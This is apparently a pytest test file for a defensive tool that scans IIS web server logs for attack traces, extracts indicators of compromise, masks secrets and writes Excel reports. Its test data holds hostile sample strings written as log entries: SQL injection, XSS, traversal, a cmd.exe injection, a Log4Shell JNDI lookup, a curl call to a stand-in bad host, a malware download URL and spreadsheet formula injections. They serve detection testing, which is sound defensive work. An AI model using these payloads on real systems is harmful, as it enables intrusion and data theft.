import gzip
import time

import openpyxl
import pytest

from iis_ioc.detections import check_header, check_url, check_user_agent
from iis_ioc.extract import analyse, clean_ip, ip_scope
from iis_ioc.mask import mask_secrets
from iis_ioc.parser import FileStats, NotAnIISLog, find_logs, read_log
from iis_ioc.report import defang, write_report
from make_sample import build

HEAD = ("#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query cs-username c-ip "
        "cs(User-Agent) sc-status sc-substatus sc-win32-status")


def row(path="/", query="-", ip="203.0.113.5", agent="Test/1.0", status="200 0 0",
        when="2026-12-16 10:00:00", method="GET", user="-"):
    return f"{when} 10.0.0.5 {method} {path} {query} {user} {ip} {agent} {status}"


@pytest.fixture
def run(tmp_path):
    def _run(*rows, head=HEAD, **options):
        log = tmp_path / "u_ex.log"
        log.write_bytes("\r\n".join([head, *rows, ""]).encode("utf-8"))
        return analyse([log], **options)
    return _run


def rules(result):
    return set(result.rule_counts)


# -- parsing ---------------------------------------------------------------

def test_unicode_line_separator_does_not_split_a_request(run):
    result = run(row(path="/a\u2028b.aspx"), row())
    assert result.records == 2
    assert result.files[0].stats.malformed == 0


def test_fields_can_change_mid_file(run):
    result = run(row(), "#Fields: date time c-ip cs-uri-stem", "2026-12-16 11:00:00 192.0.2.9 /x")
    assert ("192.0.2.9", "Connection") in result.ips


@pytest.mark.parametrize("encoding", ["utf-8-sig", "utf-16"])
def test_resaved_encodings(tmp_path, encoding):
    log = tmp_path / "a.log"
    log.write_bytes(f"{HEAD}\r\n{row()}\r\n".encode(encoding))
    assert len(list(read_log(log))) == 1


def test_gzip_and_folder(tmp_path):
    (tmp_path / "in").mkdir()
    (tmp_path / "in" / "a.log.gz").write_bytes(gzip.compress(f"{HEAD}\n{row()}\n".encode()))
    (tmp_path / "in" / "b.png").write_bytes(b"x")
    files = find_logs([tmp_path / "in"])
    assert [f.name for f in files] == ["a.log.gz"]
    assert analyse(files).records == 1


def test_httperr_url_in_one_field(run):
    result = run("2026-12-16 10:00:00 203.0.113.5 /x.aspx?id=1+union+select+2 400",
                 head="#Fields: date time c-ip cs-uri sc-status")
    assert "SQL_INJECTION" in rules(result)


def test_not_an_iis_log(tmp_path):
    log = tmp_path / "x.log"
    log.write_text("hello\n")
    with pytest.raises(NotAnIISLog):
        list(read_log(log))
    assert "W3C" in analyse([log]).files[0].problem


def test_damaged_gzip_is_reported_not_raised(tmp_path):
    log = tmp_path / "x.gz"
    log.write_bytes(gzip.compress(f"{HEAD}\n{row()}\n".encode() * 50)[:-30])
    assert analyse([log]).files[0].problem


def test_broken_line_is_counted_and_still_checked(run):
    result = run(row(), row(path="/x y/.env"))
    assert result.records == 1
    assert result.files[0].stats.first_malformed == [3]
    assert "SENSITIVE_FILE" in rules(result)


# -- detections --------------------------------------------------------------

SHAPES = [
    "/a/%E2%80%9C,x)%E2%80%A8y/.../default.aspx",
    "/a/\u201c,x)\u2028y/..+/default.aspx",               # as IIS logs a decoded path
    "/a/%25E2%2580%259C,x)%25E2%2580%25A8y/..../d.aspx",  # double encoded
    "/a/%EF%BC%82,x)%E2%80%A9y/..%20/d.aspx",
]


@pytest.mark.parametrize("url", SHAPES)
def test_nemesiis_shape(url):
    assert "NEMESIIS" in check_url(url)


def test_half_the_shape_is_only_medium():
    assert "NEMESIIS_PARTIAL" in check_url("/a/.../default.aspx")
    assert "NEMESIIS" not in check_url("/a/.../default.aspx")


@pytest.mark.parametrize("url, rule", [
    ("/(X(A))/..%2fx.aspx", "COOKIELESS_TRAVERSAL"),
    ("/(X(A))/a/..?x", "COOKIELESS_TRAVERSAL"),
    ("/(X(A))/WebResource.axd", "COOKIELESS_RESOURCE"),
    ("/uploads/sh.aspx", "WEBSHELL_NAME"),
    ("/x?c=cmd.exe+/c+whoami", "COMMAND_INJECTION"),
    ("/x?q=%2527+or+1=1--", "SQL_INJECTION"),
    ("/x?q=%3Cscript%3E", "XSS"),
    ("/x?f=..%2f..%2fwin.ini", "TRAVERSAL"),
    ("/web.config", "SENSITIVE_FILE"),
    ("/WEB~1.CON", "SHORTNAME"),
    ("/x?u=http://i.jiancai008.com/sys/iis.exe", "NEMESIIS_INFRA"),
])
def test_other_rules(url, rule):
    assert rule in check_url(url)


@pytest.mark.parametrize("url", [
    "/", "/default.aspx", "/reports/2026/december.aspx?sort=name&order=desc",
    "/(S(abcdefghijklmnopqrstuvwx))/default.aspx", "/WebResource.axd?d=abc&t=123",
    "/search?q=select+a+union+rep", "/search?q=salt+or+pepper", "/files/v1..2/readme.txt",
    "/~jsmith/home.htm", "/bundles/jquery-3.7.1.min.js?v=x", "/api/users?name=O'Brien",
    "/a.aspx?note=%22hi%22,+(ok)",
])
def test_normal_urls_are_not_flagged(url):
    assert check_url(url) == ()


def test_payload_in_user_agent():
    assert "LOG4SHELL" in check_header("${jndi:ldap://x.example/a}")
    assert "SCANNER" in check_user_agent("sqlmap/1.9")


def test_iis2bleed_needs_both_requests_close_together(run):
    first = row("/WEB~1.CON", status="404 0 0")
    assert "IIS2BLEED" in rules(run(first, row("/a.png", status="206 0 998",
                                               when="2026-12-16 10:00:20")))
    assert "IIS2BLEED" not in rules(run(first, row("/a.png", status="206 0 998",
                                                   when="2026-12-16 10:05:00")))


def test_failed_sign_ins_but_not_normal_handshakes(run):
    bad = [row(status="401 1 1326", when=f"2026-12-16 10:00:{s:02}") for s in range(20)]
    normal = [row(status="401 1 2148074254", when=f"2026-12-16 10:00:{s:02}") for s in range(40)]
    assert rules(run(*bad)) == {"BRUTE_FORCE"}
    assert rules(run(*normal)) == set()


def test_content_scan(run):
    assert rules(run(*[row(f"/p{n}", status="404 0 2") for n in range(50)])) == {"CONTENT_SCAN"}


@pytest.mark.parametrize("text", [
    "\"" * 16000, "\"," * 8000, "\",)" * 5000, "/(x(" * 4000, "/." * 8000, "/" + "." * 16000,
    "a@" * 8000, "a" * 16000, "a." * 8000, "union " * 2700, "or 1" * 4000, "${" * 8000,
    "${lower" * 2200, "http://" * 2200, "/uploads/" * 1700, "1." * 8000, "<" + " " * 16000,
    "token=" * 2700, "&" + "a" * 16000, "&a%26" * 3200, "://a:" * 3200, "%25" * 5300, "~1" * 8000,
])
def test_hostile_text_is_checked_quickly(run, text):
    start = time.perf_counter()
    run(row("/" + text.replace(" ", "+"), query=text.replace(" ", "+")))
    assert time.perf_counter() - start < 1.5


# -- extraction ----------------------------------------------------------------

def test_clean_ip():
    assert clean_ip("203.0.113.7:5512") == "203.0.113.7"
    assert clean_ip("[2001:db8::1]:443") == "2001:db8::1"
    assert clean_ip("::ffff:203.0.113.7") == "203.0.113.7"
    assert clean_ip("unknown") is None
    assert ip_scope("10.1.1.1") == "Internal"
    assert ip_scope("8.8.8.8") == "Public"


def test_forwarded_header_is_separate_from_the_connection(run):
    result = run("2026-12-16 10:00:00 10.0.0.9 /.env 203.0.113.7,+198.51.100.2:80",
                 head="#Fields: date time c-ip cs-uri-stem X-Forwarded-For")
    assert set(result.ips) == {("10.0.0.9", "Connection"), ("203.0.113.7", "Forwarded header"),
                               ("198.51.100.2", "Forwarded header")}


def test_proxy_warning(run):
    assert any("load balancer" in w for w in run(*[row(ip="10.0.0.9")] * 30).warnings())


def test_personal_details(run):
    result = run(row(query="email=a.smith%40contoso.example&phone=555-0100"))
    values = {value for _, value, _ in result.personal}
    assert {"a.smith@contoso.example", "555-0100"} <= values


def test_embedded_iocs_skip_versions_and_own_host(run):
    result = run(
        "2026-12-16 10:00:00 203.0.113.5 /x u=;curl+http://bad.example/a+https://me.example/b "
        "Chrome/120.0.0.1 me.example",
        head="#Fields: date time c-ip cs-uri-stem cs-uri-query cs(User-Agent) cs-host")
    assert ("Domain", "bad.example") in result.embedded
    assert not any("me.example" == v or v == "120.0.0.1" for _, v in result.embedded)


def test_mask():
    assert mask_secrets("/a?user=bob&password=hunter2&x=1") == "/a?user=bob&password=[hidden]&x=1"
    assert mask_secrets("https://bob:pw@h/") == "https://bob:[hidden]@h/"
    assert mask_secrets("/a?mypass_count=3") == "/a?mypass_count=3"


@pytest.mark.parametrize("name", [
    "txtPassword", "ctl00$Main$txtPassword", "ctl00%24txtPassword", "new_password", "csrf_token",
    "__RequestVerificationToken", "x-api-key",
])
def test_mask_covers_names_with_a_prefix(name):
    assert mask_secrets(f"/a?x=1&{name}=S3CRET&y=2") == f"/a?x=1&{name}=[hidden]&y=2"


def test_defang():
    assert defang("URL", "http://bad.example/a.exe") == "hxxp://bad[.]example/a.exe"
    assert defang("IP address", "203.0.113.7") == "203[.]0[.]113[.]7"


# -- Excel -----------------------------------------------------------------------

def cells(path):
    return [c for sheet in openpyxl.load_workbook(path) for r in sheet.iter_rows() for c in r
            if c.value is not None]


def test_log_values_never_become_formulas_or_links(run, tmp_path):
    nasty = ["=1+1", "@SUM(1)", "+1+1", "-1+1", "=HYPERLINK(\"http://x.example\")"]
    result = run(*[row("/.env", agent=a, user=a) for a in nasty])
    write_report(result, tmp_path / "r.xlsx")
    found = cells(tmp_path / "r.xlsx")
    assert not [c for c in found if c.data_type == "f" or c.hyperlink]
    assert set(nasty) <= {c.value for c in found}


def test_odd_characters_do_not_corrupt_the_file(run, tmp_path):
    result = run(row("/.env", agent="a\x01b\uffffc\ufffe\U0001f600"), row("/.env?" + "x" * 40000))
    write_report(result, tmp_path / "r.xlsx")
    values = [c.value for c in cells(tmp_path / "r.xlsx")]
    assert "a\\u0001b\\uffffc\\ufffe\U0001f600" in values
    assert max(len(v) for v in values if isinstance(v, str)) <= 32767


def test_secrets_hidden_everywhere_unless_asked(run, tmp_path):
    line = row("/.env", query="email=a@b.example&token=S3CRET&pwd=S3CRET")
    write_report(run(line), tmp_path / "a.xlsx")
    write_report(run(line, hide_secrets=False), tmp_path / "b.xlsx")
    assert not [c for c in cells(tmp_path / "a.xlsx") if "S3CRET" in str(c.value)]
    assert [c for c in cells(tmp_path / "b.xlsx") if "S3CRET" in str(c.value)]


def test_sample_end_to_end(tmp_path):
    log = tmp_path / "sample.log"
    log.write_bytes(build().encode("utf-8"))
    result = analyse([log])
    write_report(result, tmp_path / "r.xlsx")
    assert {"NEMESIIS", "COOKIELESS_TRAVERSAL", "IIS2BLEED", "BRUTE_FORCE"} <= rules(result)
    assert openpyxl.load_workbook(tmp_path / "r.xlsx").sheetnames[:3] == [
        "Summary", "IOCs", "Findings"]


def test_empty_log_still_counts_lines(tmp_path):
    log = tmp_path / "e.log"
    log.write_text(HEAD + "\n")
    stats = FileStats()
    assert list(read_log(log, stats)) == [] and stats.lines == 1
